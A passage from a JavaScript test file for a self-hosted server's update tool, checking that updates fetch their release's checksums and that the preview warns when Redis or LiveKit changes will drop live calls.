  assert.equal((await mixed.update(["--yes"])).exit, 0, mixed.lines.err);
  assert.ok(mixed.fetched.some((url) => url === `${origin}/releases/download/v0.2.0/SHA256SUMS`), "the running release's checksums from its own repository");
});

// Value: protects=the update says live calls drop when the new release changes Redis (LiveKit restarts with it) or
// LiveKit, and does not say so when it changes neither; fails_when=only LiveKit's own image and settings are compared;
// why_new=found on a live server (Redis replaced under a running LiveKit); seam=the preview text; no_claim=Compose
// restarting LiveKit (the real-Docker CI job swaps Redis)
test("the update's preview says live calls drop when Redis or LiveKit changes, and only then", async (t) => {
  for (const [changed, drops] of [["redis", true], ["livekit", true], ["caddy", false]]) {
    const next = release("v0.2.1", NEW, 1);
    const json = JSON.parse(next.files["release.json"]);
    json.images.app = image("app", 2);
    json.images[changed] = image(changed, 2);
    next.files["release.json"] = `${JSON.stringify(json, null, 2)}\n`;
    next.files["livekit.production.yaml"] = "livekit of v0.2.0\n";
    next.sums = Object.entries(next.files).map(([name, body]) => `${sha(body)}  ${name}`).join("\n");
    const s = server(t, { releases: [next] });
    const result = await s.update(["--yes"]);
    assert.equal(result.exit, 0, s.lines.err);
    assert.equal(/Live calls drop: the call server restarts\./.test(s.lines.err), drops, `${changed}: ${s.lines.err}`);
  }
});
